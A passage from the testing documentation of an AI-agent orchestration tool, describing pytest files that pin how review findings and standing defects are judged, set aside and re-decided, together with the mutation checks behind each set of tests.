companion `TEST_OWNERSHIP_RISK` advisory in `check_classifier_output`
flags when `testing` is selected alongside `bug-fixing`/
`feature-implementation`/`refactoring` in the same category set — a real
prior incident where one category set produced both the code change and
its own test assertions with no ownership split.
`tests/test_phase_wiring_gate.py::test_die_message_does_not_recommend_skip_overlap_judge`
pins the corrected `phase_wiring_gate` die() message: it no longer
recommends `--skip-overlap-judge` (that flag skips the earlier, distinct
phase 2¾ overlap judge and doesn't touch this gate — the old wording sent
an operator right back into the same die()). The same file pins that each
`wiring_defects` entry's `severity` is **asked for but not `required`**
(changed 2026-08-03): requiring it defeated its own purpose — a judge
omitting the field produced no schema-valid payload at all, so the gate
never ran; measured across the run corpus, every `wiring_judge`
invocation that never produced valid output (9 of 66) failed on this
field, accounting for all 18 failing submissions; relaxing it took
`wiring_judge` to 100% and the global never-valid count from 13 to 4.
Both consumers already tolerate absence, so an unlabelled entry **gates**
— matching DESIGN §8 *Findings carry a severity* ("the default is
gating"), with anti-vacuity coverage that a declared `latent_risk` is
still excluded from gating.

### Artifact-registry worker and satisfied-probe-cache invalidation

The `artifact_registry` worker (DESIGN §5) — a pre-planning worker
reading the task plus the global repo-map and emitting a small canonical
`{description, tag, path}` vocabulary injected into every planner's
context, softening (not replacing) the reconciler's tag-drift resolution
— is tested in `tests/test_artifact_registry.py` (23 tests): schema
validity, worker registration parity (in `WORKER_TYPES`, absent from
`MODEL_DEFAULT_PER_WORKER` so it resolves to sonnet,
`EFFORT_DEFAULT_PER_WORKER["artifact_registry"] == "medium"`),
model/effort resolution, phase behavior (`test_phase_returns_artifacts`,
`test_phase_drops_malformed_items` — missing `tag`/`path` dropped,
`test_phase_degrades_to_empty_on_crash` — a `WorkerError` on every
`_run_checked_loop` round degrades to `[]`), `--skip-repo-map` degrade
(only `ctx_dict["repo_map"]` build is skipped) plus the repo-map
grounding branch itself, unexercised by every other phase-behavior test
(`_make_state` always seeds `skip_repo_map=True`): `_build_repo_map`/
`_rank_repo_map` are called and a non-empty ranked map reaches the
worker's prompt when not skipped, never called when skipped, an empty
ranked map omits the `repo_map` ctx key, and a crashing
`_build_repo_map` degrades silently — ctx-injection wiring
(`test_phase_plan_injects_registry_into_ctx`), checkpoint ordering
(`test_run_phases_checkpoints_registry_before_plan` — runs between
`gather_answers` and the `plans_after_plan` block), and a
`State.save()`/reload round-trip.

`tests/test_satisfied_probe_cache_invalidation.py` is the real-moving-repo
counterpart to the `base_sha` invalidation case above: it builds a real
temp git repo and advances HEAD from sha A to sha B via a second commit,
mirroring a sibling run merging (or reverting) the deliverable between a
pause and resume (DESIGN §8 "the mid-run sibling case"). Both stale
directions are pinned: a stale `satisfied=True` at A mustn't silently
drop a subtask no longer satisfied at B, and a stale `satisfied=False`
mustn't silently keep one that's since become satisfied. A cache entry
with missing/malformed `base_sha` is treated as a miss and re-probed.
The falsifier is verified live: deleting the `cached.get("base_sha") ==
base_sha` comparison in `probe_one` (`orchestrator/leerie.py:7402`) fails
4 of the file's 5 tests with a stale drop/keep.

### Conformer/baseline hardening

The conformer/baseline hardening (DESIGN §9 *No clobbering the
implementer's work* + the base-tree baseline's `measured` field) is
tested across three files. `tests/test_clobbered_owned_files.py` covers
`_clobbered_owned_files` against real temp git repos (legit conformer
edit not flagged; revert-to-base flagged; deletion flagged; a file
outside the implementer's owned set never flagged; new file added not
flagged; the load-bearing round-0 snapshot test — a per-round HEAD misses
a round-0 clobber while the pre-loop `impl_head_sha` catches it;
empty-ref no-op), `_blob_sha`'s present/absent contract (missing-path
returns None, guarding the bare `git rev-parse <ref>:<path>` footgun),
`_restore_tree` restoring clobbered content and dropping
the conformer commit (`TestRollbackRestoresClobber`), and source-coupling
guards that both `_run_conformance_phase` and `_run_final_conformance`
snapshot before the round loop and call the guard under
`strict_conformer`.

`tests/test_normalize_pip_installs.py` covers `_is_pip_install`/
`_normalize_pip_installs` (adds `--break-system-packages` to
`pip`/`pip3`/`python -m pip install` recipe entries): the incident recipe
entries, `-e .`, `python -m pip`, idempotency, non-pip/non-install
entries untouched, other fields preserved, and normalization running
before `prov["recipe"] = recipe` in `phase_provision`.
`tests/test_base_health_baseline.py` additionally covers `_runner_missing`
(`command not found`/`No such file or directory`), the `measured` field
on baseline axes (an unmeasurable axis surfaced as "could not measure,"
folded into neither GREEN nor RED), `measured` as mandatory with no
legacy default (a `passed: False` axis missing it isn't surfaced RED),
and the N8 fix — every BLT axis command is invoked as exact argv
`["bash", "-c", cmd]`, never a login shell (`-lc`), since a login shell
sources `/etc/profile`/`~/.bash_profile` and discards Docker-ENV-only
PATH additions (mise's shims dir) — a source pin, an argv-capture pin,
and a regression control reproducing the PATH-loss mechanism against
real subprocesses.

### A red test result reaches the conformer by its cases (#675)

`tests/test_blt_results_no_verdict_cases.py` pins DESIGN §9 *A red test
result is handed over by its cases, as B\* typed them*. Two tests drive the
real path — a real git repository, a real pytest test that fails on its
first run and passes on the next (its reruns disagree), real
`_measure_axes`, the real B\* confirm, `_run_final_conformance` and
`_redecide_final_defects`, with only `claude_p` stubbed — and assert the
exact `BLT_RESULTS:` tests lines each conformer received: round 0 (no
verdict of the tree yet) names the case and its message as not yet
confirmed; round 1 and the re-decision on the tree that ships (the
`test_id_diff` of that tree typed it `resource_affected`) render
`UNMEASURED` with "its reruns disagreed", never `FAILED` and never the
output tail. The pure tests cover a mixed result (`new`, pre-existing by
`pre_existing` and by being no candidate on the verdict's `final_ids`, an ID
the verdict never saw, and the three no-verdict reasons), a verdict of
another tree or with `ids_unknown` typing nothing, and a result naming no
case keeping its tail. Before #675 every one failed: the block read
`tests: FAILED` over the tail.

### A defect's standing comes from the tree that ships (#495)

`tests/test_defect_standing_from_shipped_tree.py` pins DESIGN §9 *The final
conformance's verdict is of the tree that ships* for #495: the real
`_run_pr_review`, `_run_final_conformance`, `_run_delivery_redrive` (the
implementer reports the handed defects already fixed and commits nothing;
its own judgment of the defects, `judge_defects`, held off by
`_redrive_judged_after` so the re-decision these tests judge is the one
after it — `tests/test_redecided_defects_are_redriven.py` covers that
judgment), `_stop_for_intent_questions`, `_redecide_final_defects`,
`_run_shipping_pr_review` and `_decide_outcome`, on the
`tests/test_delivery_redrive.py` `World` (real git, State and run
repository); only `claude_p` is stubbed. Paths covered: the #495 replay on
an unmoved tree (both standing defects shown as `defect-<j>`, re-judged,
gone, outcome `done`); a still-present defect a silent re-judge leaves
unmentioned stays, on an unmoved and on a moved tree (where the second
review misses it too); an explicit `defect-<j>` set-aside as `incorrect`
clears only with a quote that is in the shipped file; a finding only the
shipped tree's review makes is judged (`prs-0`) and counted, and the pass's
rounds never saw it; one re-judge call, no re-entry into the final
conformance or the re-drive, none on resume; a settled verdict answers only
the same finding (by content, across renumbering) set aside for the same
reason. The defect-contract finding is scoped by the latest contract verdict
(judge 535b), checked on three paths:
- A contract unmet before the pass and met by the recheck is shown to the
  pass's rounds but not to the re-decision. A correct `incorrect` set-aside
  of it is then no `set_aside_unsettled` veto, and the outcome is `done`, on
  both an unmoved and a moved tree.
- One the recheck still calls unmet stays shown with the pass's own text.
  The same set-aside, with nothing settled for it, is asked of the resolver
  (#638), and the resolver's `yes` makes it a `set_aside_refused` defect, so
  the run is `unconverged`.
- The pass's settled `no` for that set-aside is reused there, and the
  outcome is `done`.

`tests/test_shipped_review_findings_are_never_scoped_out.py` pins the same
section's scope rule on the same real path and `World`: the met-item scope
applies to the first review's findings (`pr-<k>`, bench F2) only, never to
the shipped tree's review's own (`prs-<k>`). Paths covered: a verified
shipped-only finding on an item final detection calls met is shown
(`prs-0`; the item-less `pr-1`, whose quote the later step removed, is not
shown, #1064) while the first review's finding on that same met item
stays scoped out in the same round, and the outcome is `unconverged` on it
(judge 535 P1b); with `_PR_REVIEW_SHOWN` first-review findings on the met
item, the scope drops them before the display bound, so the shipped review's
finding is still shown and counted; the standing-defects note asks for an answer to every
`defect-<j>` and says an unanswered one leaves once its code changed, which
is what a silent re-judge of #495's two fixed defects then does (`done`).
Its fixture holds off the re-drive's own judgment the same way
(`_redrive_judged_after`).

The same file pins #638 on that path. The resolver runs through the real
`_settle_intent_question`, with only `claude_p` stubbed. A set-aside of the
shipped review's finding (`prs-0`, `deliberate`) has no settled verdict by
construction, so the re-decision asks the resolver under
`intent-finding-shipped-<hash>`:
- The resolver's `no` lets the set-aside stand: no residual defect, and the
  outcome is `done`. Before #638 it was `unconverged` on
  `set_aside_unsettled`.
- Its `yes` is a `set_aside_refused` defect, `driven`, and the outcome is
  `unconverged`.
- A question it leaves open stops the run after the re-decision
  (`EXIT_NEEDS_ANSWERS`, that question pending), with a
  `set_aside_unsettled` row standing until then.
  - The operator's `no` is applied to the record and the outcome is `done`,
    with nothing asked again.
  - The operator's `yes` replaces the row with the refused set-aside, and
    the pass's own `_apply_set_aside_answers` is not handed the question.
- A question a later re-decision no longer has open is stale: it is not
  asked, the outcome is `done`, and the PR lists it as not asked.

Mutations: with the resolver call removed, the resolver tests fail, and
`test_final_defects_of_the_shipping_tree.py`'s never-settled set-aside fails
too, since it is now asked and adds no veto on a still-unmet item. With
`_apply_shipped_set_aside_answers` a no-op, both operator-answer tests fail.

### A review finding is shown only on a tree that has its quote (#1064)

`tests/test_review_finding_shown_only_on_its_tree.py` (2 tests) pins DESIGN
§9 *A review finding is evidence about the tree it quotes*: the real
`_run_pr_review`, `_run_final_conformance`, `_run_delivery_redrive` and
`_redecide_final_defects` with its real adjudication, on the
`tests/test_delivery_redrive.py` `World` (real git, State and run
repository); only `claude_p` is stubbed. Paths covered: the d464e0d1 shape —
the first review flags LATE (item 0) and EMPTY, a later step removes LATE's
code, item 0 stays unmet on the tree that ships, the re-decision's fixer sets
aside every shown finding as `larger_change` and the resolver says the task
requires it: the round is shown only `pr-1` (EMPTY's quote), no residual row
is about LATE, and no set-aside question asks about it; and a pass round
after one that removed LATE's code is shown only `pr-1`, where the first
round was shown both. Both fail on `origin/main` and with
`_review_finding_on_tree` returning True (mutation), where the re-decision
mints `[pr-0] late results are dropped` as a refused set-aside.

`tests/test_defect_standing_from_shipped_tree.py`'s `Workers` gained
`pass_reports`: its `_run` (and `_met_world` in
`tests/test_shipped_review_findings_are_never_scoped_out.py`) commit the later
step before the pass, so the pass is no longer shown the first review's
findings whose quotes it removed; the stub pass reports LATE and EMPTY
whatever it is shown, as those tests' premise says. Two expectations that a
round is shown a first-review finding whose quote the shipped file no longer
has now expect only `prs-0`, and `tests/test_final_defects_of_the_shipping_tree.py`'s
set-aside fixture, a `verified` finding with an empty quote no review can
make, quotes `return 1` on line 2 of the shipped `src.py`.

### A defect's location is typed, never read out of its words (#770)

`tests/test_standing_defect_typed_location.py` pins DESIGN §9 *A defect's
location is typed, never read out of its words* for #770: the real
`_run_pr_review`, `_run_final_conformance` (which records the defect it
leaves, with its typed `file`) and `_redecide_final_defects`, on the
`tests/test_delivery_redrive.py` `World` (real git, State and run
repository); only `claude_p` is stubbed. Paths covered: the #770 replay (a
`where` of `<file> <symbol>`, its file changed by a later step, the
re-decision silent: the defect leaves, logged as "not the file the pass
found it in"); the same defect with its file unchanged stays; `where` and
`file` naming different files, where only the typed `file` decides; the
re-decision's note shows each standing defect with its `file` and `line`;
the re-drive's routing (`_solution_defect_file`) reads `file`, never
`where`; a defect built from a review finding's set-aside carries that
finding's path and line range (`_set_aside_findings`,
`_unsettled_set_aside_defect`, `_residual_defect_row`, `_defect_location`);
and the conformer's schema requires `file` while
`_validate_conformance_result` rejects an empty `file` or a `line` below 1.
All seven fail on main, where `where` was split on `:`; with that split put
back in `_defect_location`, the replay, the `where`/`file` disagreement and
the routing test fail.

### A defect anchored to a required item is decided by its item (#776)

`tests/test_standing_defect_item_anchor.py` pins DESIGN §9 *A defect's
location is typed, never read out of its words* and *The final conformance's
verdict is of the tree that ships* for #776: the real `_run_pr_review`,
`_run_final_conformance` (whose round sets aside `unmet-0` and whose intent
resolver answers that the task requires it, so the pass records a
`set_aside_refused` defect with no `file`) and `_redecide_final_defects`, on
the `tests/test_delivery_redrive.py` `World` (real git, State and run
repository); only `claude_p` is stubbed. Paths covered: the refused
set-aside carries `item` 0 (`_finding_location`, `_residual_defect_row`);
the #776 replay (a later step, final detection's verdict `met` for item 0 on
the tree that ships: the defect leaves before the round, logged as "left
before the round — required item 0 is measured met on the tree that ships",
and the round is never shown it); it stays while item 0 is `unmet`,
`unknown`, `external` or has no row, and when the `met` is of the tree
before the later step; `_item_met_on_shipping_tree` reads only a full `met`
of the given tree, never `other_parts`, a ratchet-unverified item or a
crashed judge; and `item` is carried only as a non-bool int. All nine fail
on main, where the defect has no `item` and `_standing_defect_cleared`
returned at `if not path`; with the item exit disabled in
`_standing_defect_cleared`, the replay fails.

#978 extends the same file (DESIGN §9 *What the re-decision judges, and how
a defect leaves it*): the replay runs with the re-decision's round answering
`defect-0` `holds`, quoting only a function's name, and the defect still
leaves before the round; with item 0 `unmet` and that `holds` answer it is
shown and stays, logged "required item 0 is not measured met on this tree",
never "the round answers it still holds"; the pass's refused set-aside of
`unmet-contract` (`delivery_gate.contract_before` unmet) carries
`contract: True` and no `item`, leaves before the round when
`contract_after` is `met` (with and without `holds`), and stays when it is
`unmet` — the contract's finding, shown again and left unanswered, is a
candidate row (#968) the restatement judge names this defect for, so it
stays as that finding's one row, never logged as kept by the round's
`holds`;
`_finding_location` and `_residual_defect_row` carry `contract` only as
`True`. Of the file's 14 tests, 7 fail on main (the `holds` replay keeps
item 0's defect though its item is met there). With the scoping in
`_redecide_final_defects` undone, the four leave-before-the-round tests
fail; with the contract branch of `_standing_defect_overturned` disabled,
the two contract-met tests fail.

### A standing defect is answered by its id, never matched by its words (#778)

`tests/test_standing_defect_answered_by_id.py` pins DESIGN §9 *What the
re-decision judges, and how a defect leaves it* for #778, on the
`tests/test_defect_standing_from_shipped_tree.py` harness (real
`_run_pr_review`, `_run_final_conformance`, `_run_delivery_redrive` and
`_redecide_final_defects`; real git, State and run repository; only
`claude_p` stubbed). Paths covered: a standing defect whose code at its
location changed and that the round answers `STANDING_DEFECT_HOLDS` by its
id stays, as the standing row itself with its `_solution_defect_key`
unchanged, and the outcome is `unconverged` on it; the control, the same
tree with a silent round, lets it leave (`done`); three re-decisions on
successively moved trees, each answering `holds`, keep exactly one row with
one key (#778's growth); `holds` beside an `incorrect` whose quote is in the
file keeps it, while that `incorrect` alone clears it; and the note
(`_format_standing_defects_note`) names `STANDING_DEFECT_HOLDS` as the
still-holds answer, keeps restatement out of `solution_defects`, and gives
the ids `_standing_defect_answers` matches. On main (the constant written as
its literal), four of the five fail and the silent control passes; with the
`holds` check removed from `_standing_defect_cleared`, the three
`holds`-answer tests fail.

### A standing defect the same as a set-aside finding leaves with its decision (#785)

`tests/test_standing_defect_same_finding_settled.py` pins DESIGN §9 *One
finding, one decision* for #785, on the
`tests/test_defect_standing_from_shipped_tree.py` harness (real
`_run_pr_review`, `_run_final_conformance`, `_run_delivery_redrive`,
`_redecide_final_defects`, `_apply_shipped_set_aside_answers` and
`_decide_outcome`; real git, State and run repository; only `claude_p`
stubbed). The review of the tree that ships reports a standing defect's
finding again on a required item (`prs-0`); the round sets it aside and links
the standing defect to it (`STANDING_DEFECT_RESTATED`, the finding's id as
`quote`). Paths covered: the resolver leaves the question open, the operator
answers `no` at the stop, and the linked standing defect leaves with the
set-aside's row (the open record carried its `_solution_defect_key`; outcome
`done`); the resolver's `no` in the round takes it out in that same
re-decision, beside a `holds` answer too; the control, the same `no` with no
link, keeps it; a `yes` keeps it as that finding's one row (#789, below); an operator's
`no` after an unlinked round is reused by a later re-decision that links it,
without asking the resolver again; the link checked on typed fields only
(`_standing_defect_restates`: shown, set aside, on a required item, same
`file`, or same item for a defect with none); and the note names the value
the code reads. On main bd37ca5b7 (the constant written as its literal), five
of the seven fail — the three real-path ones on the standing row still there —
and the control and the `yes` case pass; with the exit removed from
`_standing_defect_cleared` two fail, and with the removal skipped in
`_apply_shipped_set_aside_answers` one fails.

### A standing defect with no location leaves by a verified `incorrect` (#803)

`tests/test_standing_defect_no_location.py` pins DESIGN §9 *A defect's
location is typed, never read out of its words* and *What the re-decision
judges, and how a defect leaves it* for #803, on the
`tests/test_defect_standing_from_shipped_tree.py` harness (real
`_run_pr_review`, `_run_final_conformance`, `_run_delivery_redrive`,
`_redecide_final_defects` and `_decide_outcome`; real git, State and run
repository; only `claude_p` stubbed). The pass's two standing rows are made
location-less as a record from before `file` was required is (no `file`,
`line`, `line_end` or `item`), and the tree that ships has fixed both. Paths
covered: the #803 replay (both answered `incorrect` by id, each quoting code
in the tree that ships: both leave, logged "its quote in a file of the tree
that ships", outcome `done`, and the round was shown both with `file` "");
an `incorrect` whose quote is in no file of that tree keeps its row and is
logged "answered `incorrect`, but its quote is not in any file of this
tree", never "not answered", while the other, verified, leaves; silence
keeps a row ("not answered") and `incorrect` beside `holds` keeps one (the
`holds` log); a defect with a `file`, its code unchanged there, answered
`incorrect` with a quote not in that file stays and is logged "answered
`incorrect`, but its quote is not in src/b.ts on this tree"; and the note
asks for the quote in any file of the tree when there is no `file`, without
promising an unanswered one leaves. On main 913ad2c1e four of the five fail
— the replay, both unverified-answer logs and the note — and the
silence/`holds` control passes; with the clearing branch
disabled in `_standing_defect_cleared` (`_quote_in_tree` never consulted) the
two that need a defect to leave fail.

### A standing defect answered `incorrect` is adjudicated, not cleared on the quote (#885)

`tests/test_standing_defect_incorrect_adjudicated.py` pins DESIGN §9 *One
claim, one decision* for #885, on the
`tests/test_defect_standing_from_shipped_tree.py` harness (real
`_run_pr_review`, `_run_final_conformance`, `_run_delivery_redrive`,
`_redecide_final_defects`, `_apply_shipped_set_aside_answers`,
`_intent_open_questions` and `_decide_outcome`; real git, State and run
repository; only `claude_p` stubbed). The round answers a standing defect
whose code is still in the file `incorrect`, quoting a line that is in the
shipped file but does not answer it. Paths covered: the resolver, asked the
set-aside question of the defect's words and that quote (under
`_standing_defect_qid`), decides `yes` and the defect stays as its own row,
outcome not `done`; its `no` takes it out, outcome `done`; left open, the
defect stays, its question is listed open (`row` None, `restated` and
`same_as` its key) and asked at the stop, and the operator's `no` takes it
out while a `yes` keeps it with nothing beside it; a later re-decision on
a tree changed in any file asks again (since #972 the claim is about the
tree, not the defect's file); and #885's sequence, the same finding back as `prs-0` on
the next tree, linked to the standing defect it restates, adds no row.
`tests/test_standing_defect_no_location.py` adds the location-less case
decided `yes` (both stay), and its #803 replay, the `incorrect` control in
`tests/test_standing_defect_answered_by_id.py` and the quote-present half of
`tests/test_defect_standing_from_shipped_tree.py`'s `incorrect` test now set
the resolver's `no`. On main c1989b962 all six new tests fail; with the
decision check removed from `_standing_defect_cleared` (a verified quote
clears it again) five of the six fail, plus the location-less `yes` case.

### A standing defect fixed in another file is asked, whatever its quote (#972)

`tests/test_standing_defect_fixed_elsewhere.py` pins DESIGN §9 *One claim,
one decision* for #972 on the same harness: the EMPTY defect stands at
`src/b.ts:2`, and the tree that ships gains a fix in `test/fixture.ts` with
`src/b.ts` byte-identical. Answered `incorrect` quoting the fixture, the
resolver is asked (its sid `intent-resolver-<_standing_defect_qid(d,
"tree:<shipping tree>")>`), decides `no`, the defect leaves with the logged
reason and the outcome is `done`; answered quoting the fixing commit's
subject, in no file, it is still asked, and `yes` keeps it as its own row;
and the claim's `about` is the shipping tree, so two trees that differ only
in another file are two questions. The rule changed four existing tests:
the reuse test in `tests/test_standing_defect_incorrect_adjudicated.py`
(another file changing now asks again), the off-file-quote tests in
`tests/test_standing_defect_no_location.py` (location-less and typed: now
adjudicated) and `tests/test_defect_standing_from_shipped_tree.py`'s
`incorrect` test (an off-file quote decided `yes` stays, `no` leaves);
three more changed only the text they assert: the logged reason of the #803
replay in `tests/test_standing_defect_no_location.py` and of
`test_962_a_defect_a_kept_round_fixed_leaves`, and the note's wording in
`test_the_note_says_where_a_location_less_answer_is_checked`. With
origin/main's `_standing_defect_incorrect_claim` put back, all three new
tests and those four fail.

### A claim about the code is of the code the finding names, decided by a majority of draws (#1032)

`tests/test_set_aside_code_claim_scope.py` (8 tests; DESIGN §9, §11 source
(b), #1032) on the same harness, the shipped review's finding (`prs-0`, on
EMPTY's line) set aside as `incorrect`, the resolver answering each draw in
turn: a settled `yes` is reused by the next re-decision after a commit
appending 40 lines to the same file (its `about` unchanged, no draw taken,
the `set_aside_refused` row keeping its re-drive key); a commit changing the
finding's own line changes `about` and no settled verdict answers it; draws
`no`, `yes`, `yes` decide `yes` (three sids `intent-resolver-<qid>-s<n>`,
each draw's answer kept) and the finding stays `set_aside_refused`; `no`,
`yes` and an unsettled draw leave the question open (`no_majority`) and the
finding `set_aside_unsettled`; a `larger_change` set-aside is still one
draw; and the rows a finding is carried as (unanswered, unsettled) under two
review ids are one `_solution_defect_key`, another finding another. Plus
`_finding_code_text` on its own: with a parser, the smallest enclosing
definition, unchanged when lines move or another definition changes,
changed when its own body does (`needs_parser`); without one, the typed
lines, and None past the file's end. On origin/main 7 of 8 fail (the scope
test passes); with `_finding_code_text` dropped from `_set_aside_about`
(the whole-file blob again) the two `about` tests fail; with one draw
(`samples` 1) those two and the two majority tests fail; with
`_defect_identity` ignoring `finding_key` the identity test fails. Seven
existing files now pin a claim about the code as three draws of one
question (`-s<n>` sids) instead of one call, and
`tests/test_incorrect_set_aside_asks_the_code.py` its `about` as
`code:<sha256 of [path, the finding's line]>`:
`tests/test_incorrect_set_aside_asks_the_code.py`,
`tests/test_defect_standing_from_shipped_tree.py`,
`tests/test_standing_defect_answered_by_id.py`,
`tests/test_standing_defect_answers_checked.py`,
`tests/test_standing_defect_fixed_elsewhere.py`,
`tests/test_standing_defect_incorrect_adjudicated.py` and
`tests/test_standing_defect_no_location.py`.

### Both answers to a standing defect are checked, and a fixer answers each defect typed (#979)

`tests/test_standing_defect_answers_checked.py` pins DESIGN §9 *One claim,
one decision* (both answers checked) and §8 *Delivery re-drive* rule 1 *A
fixer answers every defect it is handed, typed*, on the
`tests/test_defect_standing_from_shipped_tree.py` and
`tests/test_redecided_defects_are_redriven.py` harnesses (real git, State,
run repository, `_run_delivery_redrive`'s result handling and
`_redecide_final_defects`; only `claude_p` stubbed). Paths: a `holds` whose
quote is not in the shipped file is no answer, so the defect whose review
quote is gone leaves (its control, quoting the shipped line, keeps it); a
kept re-drive group's `already_fixed` answer, recorded by its key on the
group, quoting the shipped line, is asked of the resolver over a verified
`holds` — `no` takes the defect out, `yes` keeps it; a `not_attempted`
answer asks nothing; a group that answered `not_attempted` and was found
again is not handed on as an attempt, while the same world answering
`fixed` is; the note shows each defect's `defect_key` and the DEFECT ANSWERS
paragraph; `_redrive_defect_answers` keeps only handed keys and known
answers. The `holds` tests in `tests/test_standing_defect_answered_by_id.py`
quote the shipped line, and its `holds`-plus-`incorrect` test (and
`tests/test_standing_defect_no_location.py`'s) is now adjudicated;
`tests/test_refound_defect_carries_its_attempts.py`'s groups answer
`fixed`, and the re-drive stub of `tests/test_redecided_defects_are_redriven.py`
answers each handed defect; and the resolver's question names a re-drive
fixer's typed answer and what it ran, while the round's own `incorrect`
keeps its wording. A fixer's claim is asked whatever its quote, as #972
asks an `incorrect`, so the re-drive harness of
`tests/test_redecided_defects_are_redriven.py` answers the resolver as an
honest reader of the checkout it is asked about. On main 469ca61ef, 7 of the
9 new tests fail (the two controls pass). Mutations: a `holds` kept
unchecked fails 1; a `holds` vetoing the claim again fails 2; the re-drive
claims never read fails 2; every refound group an attempt again fails 1.
`tests/test_introduced_defect_carries_its_fix.py`'s
`test_a_cleared_defect_the_author_did_not_answer_fixed_is_no_keep_fixed`
pins the same rule on #980's `keep_fixed`: a kept group that answered a
defect `not_attempted` still wrote the new defect's lines and is its
author, but the cleared defect is no case its change fixed, so
`keep_fixed` is empty; `test_an_untried_round_is_not_handed_on_as_an_attempt`
asserts the same of NEW's entry beside LATE's. It fails on main 469ca61ef, and fails again with the
`fixed` filter on `keep_fixed` removed.

### A standing defect's `holds` is checked where the defect is (#1063)

`tests/test_standing_defect_holds_at_location.py` pins DESIGN §9 *One claim,
one decision* (a `holds` quote is the code at the defect's location), on the
`tests/test_defect_standing_from_shipped_tree.py` harness (real git, State,
run repository, `_run_final_conformance`, `_run_delivery_redrive` and
`_redecide_final_defects`; only `claude_p` stubbed). Paths: a `holds`
quoting a signature that is in the file but away from the defect's fixed
line is no answer, so the defect leaves by the code exit (its control,
quoting the defect's own still-wrong line, keeps it); a commit adding two
lines above the defect after the pass carries its line 2 to line 4, and a
`holds` quoting line 4 keeps it; with the defect's typed line stale on its
judgment's tree, a `holds` quoting the line its review quote stands on is an
answer, by the logged reason, with the review quote as written and with a
leading diff marker; `_lines_carried` through a changed run, a deleted line
and an unchanged tree; `_quote_at_lines` over every occurrence, across lines
and blank lines; and the note asks for the code on the defect's lines and
says a name or a signature elsewhere is no answer; and at several
repositories the review quotes that locate a defect are the bound
repository's own (`_own_repo_finding`), and with one repository, every
finding at its lines. On main e5e8cb12d, 5 of the 8 tests then in the file
fail (the control and both review-quote cases pass); on fb9c19d0e, the
base it was rebased onto, the same 5 of those 8 fail. The bound-repository
test reads the helper this change adds (main filtered the same list
inline), and fails with the filter dropped from
`_standing_defect_review_quotes`.
Mutations: the whole-file substring check restored fails 1; the line
carrying dropped fails 1; the review-quote locations dropped fails 2; only
the review quote as written tried fails 1. The `holds` tests of
`tests/test_standing_defect_answers_checked.py` and
`tests/test_standing_defect_answered_by_id.py` quote the defect's own line,
and pass unchanged.

### A set-aside linked to a standing defect adds no row of its own (#789)

`tests/test_set_aside_restating_standing_defect_one_row.py` pins DESIGN §9
*One finding, one decision*'s one-row rule for #789, on the same harness
(real `_run_pr_review`, `_run_final_conformance`, `_run_delivery_redrive`,
`_redecide_final_defects`, `_adjudicate_set_asides`,
`_apply_shipped_set_aside_answers` and `_decide_outcome`; only `claude_p`
stubbed). The round sets aside the shipped review's `prs-0` and links the
standing defect to it. Paths covered:
- the resolver's `yes`: the residual defects are exactly the standing row,
  with its `_solution_defect_key` unchanged and the question `driven`;
- the finding restated at shifted lines, the standing defect's own review
  quote gone from its lines: decided `yes`, it is still exactly the
  standing row, neither lost to the code exit nor swapped for a refused row;
- the question left open: exactly the standing row, the open record's `row`
  None and its `restated` the standing key; the operator's `yes` at the stop
  then adds nothing, and the outcome is not `done`;
- two re-decisions on successive trees, each linked and decided `yes`: the
  standing set is the same one row both times;
- the control, the same `yes` with no link: the refused set-aside is still a
  row of its own beside the standing defect.

#785's `yes` test and the open-question assertion in its operator-`no` test
now pin one row as well. On main 2b4b4620e four of the five fail and the
control passes. Each code change undone fails at least one test:
- the refused row appended for a linked `yes` in `_adjudicate_set_asides`:
  three fail;
- the unsettled row appended for a linked open question: one fails;
- the refused row appended on an operator `yes` with `restated` set: one
  fails;
- the linked exit removed from `_standing_defect_cleared`: one fails.

The same file pins DESIGN §9 *Every row a re-decision adds is asked first*
(#789's second report: a reworded report became a second row too). There,
the round does not link the standing defect itself, and the restatement
judge's stub (`restatement_reply` in
tests/test_defect_standing_from_shipped_tree.py) answers instead:
- a reworded report of `defect-1` at its site, named by the judge: the
  residual defects are exactly the standing row, its key unchanged, and
  `restatements` is `{"reported-0": "defect-1"}`;
- the report path's control, the judge naming none: the reported row and
  the standing row;
- a reworded report at shifted lines, the standing defect's review quote
  gone from its lines: still exactly the standing row (neither lost to the
  code exit nor dropped with its restatement);
- a set-aside the round did not link, named by the judge, decided `yes`: no
  refused row;
- the same set-aside left open: no unsettled row, `restated` and `same_as`
  the standing key; the operator's `yes` adds nothing, a `no` takes the
  standing defect out;
- a judge link that fails the typed location check: no row added, open or
  after the operator's `yes`, but a `no` does not take the standing defect
  out (`restated` empty, `same_as` its key);
- a judge that never answers every candidate: sent back once with the
  missing ids, then the re-decision's `error`, with no `residual_defects`;
- `_restatement_issues` on values: a complete answer, an unknown
  `same_as`, a duplicate, an unknown id, and missing answers.

On origin/main 2fd0d6c9b (with this file and its two harness files copied
in), 12 of the file's 13 tests fail and the unlinked control passes. Each
change undone fails at least one test:
- the judge's links ignored (`judged = {}` after the call): five fail;
- the `j in judged.values()` exit removed from `_standing_defect_cleared`:
  one fails (the shifted-lines report);
- `same_as` ignored on the operator's `yes`: one fails (the other-file
  link);
- the typed location check skipped for a judge's link: one fails (the
  other-file link).
Existing stubs that meet the judge answer it: the `Workers` of
tests/test_defect_standing_from_shipped_tree.py and
tests/test_redecided_defects_are_redriven.py, and `_stub` plus one test's
`fake` in tests/test_final_defects_of_the_shipping_tree.py, whose recorded
worker sequence is now `conformer`, `restatement_judge`, `intent_resolver`.
Tests pinning the exact sequence of a re-decision's workers now include the
judge after its conformer round, where that round has standing defects and
candidate rows: three in
tests/test_shipped_review_findings_are_never_scoped_out.py and two in
tests/test_defect_standing_from_shipped_tree.py.
tests/test_resolve_models.py and tests/test_resolve_efforts.py list
`restatement_judge` (sonnet, effort medium).


### Two new rows of one defect are one row (#886)

`tests/test_new_rows_of_one_defect_one_row.py` pins DESIGN §9 *Two new rows
of one defect are one row*, on the same harness (real `_run_pr_review`,
`_run_final_conformance`, `_run_delivery_redrive`, `_redecide_final_defects`,
`_restatement_links`, `_adjudicate_set_asides` and
`_apply_shipped_set_aside_answers`; only `claude_p` stubbed). The shipped
review reports one defect twice (`prs-0`, `prs-1`, on required item 0 at
the same code), and the round sets both aside. Paths covered:
- the judge names `prs-1` the same defect as `prs-0`, decided `yes`: one
  refused row, of `prs-0`, beside the standing defect; one resolver call;
  `same_defects` is `{"prs-1": "prs-0"}`;
- nothing standing: the judge is still asked (two candidates), giving one
  refused row and one resolver call;
- the control, the judge linking neither: two refused rows and two resolver
  calls, so words and lines are never compared in code;
- the group's question left open: one open entry (the owner `prs-0`'s) and
  one unsettled row; the operator's `yes` leaves one refused row;
